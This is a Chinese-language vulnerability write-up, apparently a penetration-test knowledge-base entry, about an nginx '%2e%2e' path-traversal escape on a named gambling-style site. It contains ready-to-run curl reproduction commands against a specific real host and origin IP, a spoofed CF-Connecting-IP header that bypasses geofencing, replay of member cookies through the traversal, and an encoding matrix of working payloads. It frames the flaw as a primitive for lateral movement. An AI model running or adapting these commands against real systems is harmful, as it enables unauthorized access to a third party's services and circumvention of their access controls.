## 现象

`www.nova88101.net` 的 nginx 为 `/OAuth` 配了独立的反向代理 location。该 location 的路径归一化可被**单层** `%2e%2e` 解开，请求跨 location 逃逸回站点根。

同一目标此前已确认 `/blockIp/%2e%2e` 可绕过地域围栏（kb#683）；本条是**另一个 location**，且增量在于：

- 在公开 CDN 通道（SG 代理 103.164.55.81:3128）上同样成立 —— 而 `curl /blockIp/%2e%2e` 走公开通道只 307→`/`；
- `/api/OAuth/*` 是一批**不经过 Next 中间件**、由 nginx 直接反代到同一 ASP.NET 应用的匿名面。

## 对照实验（`curl --path-as-is`，源站 `--resolve 54.151.213.139` + `CF-Connecting-IP: 202.188.0.1`）

| # | 请求 | 结果 |
|---|------|------|
| 1 | `GET /` | 200，250643B，md5 `0389bd2354b4`（基线） |
| 2 | `GET /OAuth/%2e%2e` | **200，250643B，md5 `0389bd2354b4`**，`x-middleware-rewrite: /default/home-static/2` —— 与 #1 逐字节相同 |
| 3 | `GET /OAuth/%2e%2e`（公开通道 SG 代理） | 200，同 md5（该通道可行） |
| 4 | `GET /blockIp/%2e%2e`（公开通道） | 307 → `/`（对照：同法在另一 location 不成立） |
| 5 | `POST /api/AccountStrict/GetCustProfile`（会员 Cookie，`{}`） | 200，1274B，`x-middleware-rewrite: http://membersite-bf.api/api/AccountStrict/GetCustProfile` |
| 6 | `POST /OAuth/%2e%2e/api/AccountStrict/GetCustProfile`（同一 Cookie） | **200，1274B，同一 rewrite 目标**，body 仅 randomId/traceId 不同 —— 穿越后业务语义不变 |
| 7 | `GET /api/OAuth/Line/Login?siteId=1` | 302，`location: https://access.line.me/...`，`redirect_uri=https://www.nova88101.net/OAuth/Line/1/callback`，`set-cookie: .AspNetCore.Correlation.*; path=/OAuth/Line/1/callback`，`x-trace-id: <32hex>`，**无 `x-middleware-rewrite`** |
| 8 | `GET /OAuth/%2e%2e/health`、`/OAuth/%2e%2e/api/health` | 404，9199B，`text/html`（Next `_not-found`）—— 裸 `/health`、`/api/health` 均 200 |
| 9 | `POST /OAuth/%2e%2e` | 303，`location: /` |
| 10 | `HEAD /OAuth/%2e%2e` / `OPTIONS /OAuth/%2e%2e` | 200 / 405 |

## 编码矩阵

- **可用**：`%2e%2e`、`.%2e`、`%2E.`（大小写与混合写法均成立）
- **失效**：`%252e%252e`（双编码，不逃逸）、`..%2f`（不逃逸，被当普通段）、`%2e%2e/%2e%2e`（≥2 段点段 → nginx 400）

## 复现命令

```bash
H=www.nova88101.net; IP=54.151.213.139
CURL="curl -sk --path-as-is --resolve $H:443:$IP -H CF-Connecting-IP:202.188.0.1"

# 基线
$CURL -o root.html -w '%{http_code} %{size_download}\n' "https://$H/"
# 穿越
$CURL -o out.html -D hdr.txt -w '%{http_code} %{size_download}\n' "https://$H/OAuth/%2e%2e"
md5sum root.html out.html     # 必须相同 = 穿越生效
grep -i x-middleware-rewrite hdr.txt

# 跨 location 到业务面（需会员 Cookie）
$CURL -H 'Cookie: .EA.Public=<REDACTED>; .EA.Private=<REDACTED>' \
  -H 'Content-Type: application/json' -X POST --data '{}' \
  "https://$H/OAuth/%2e%2e/api/AccountStrict/GetCustProfile" -D -

# 证明该分支绕过 Next 中间件（看有无 x-middleware-rewrite / 有无 x-trace-id）
$CURL -D - -o /dev/null "https://$H/api/OAuth/Line/Login?siteId=1"
```

## 判据

- 穿越请求与裸路径的 **status/size/md5 完全一致** → 穿越真实生效（只比状态码会误判）；
- 有 `x-middleware-rewrite` 且值为同一目标 → 穿越不改变后端路由语义；
- `/api/OAuth/*` 响应带 `x-trace-id`、带后端生成的 `redirect_uri`/Cookie `path`，且**不带** `x-middleware-rewrite` → 该分支由 nginx 直连后端，Next 中间件被绕过；
- `__rewrites` 路径 404/9199B → 穿越后重写规则不匹配，属已知缺陷面，不是绕过失败。

## 原理与危害

nginx 匹配 location 前缀后，把 `%2e%2e` 解码归一并消解，向上跨出 location 边界落回 `/`，再由同一 server 的路由规则命中真实前缀。单独危害是反向代理拓扑与归一化语义泄露（未拿到新权限数据 → low），但可作为跨 location 逃逸 / 中间件旁路的原语，配合其它 location 与后端路由横向使用。

## 注意

- 必须 `--path-as-is`；必须做等价对照。
- 结论按通道区分记录：公开通道可用时优先公开通道，源站直连需 `-k` 与可信来源 IP。
- 同源其它前缀（如 `/blockIp`）不要照搬结论，逐个 prefix 实测。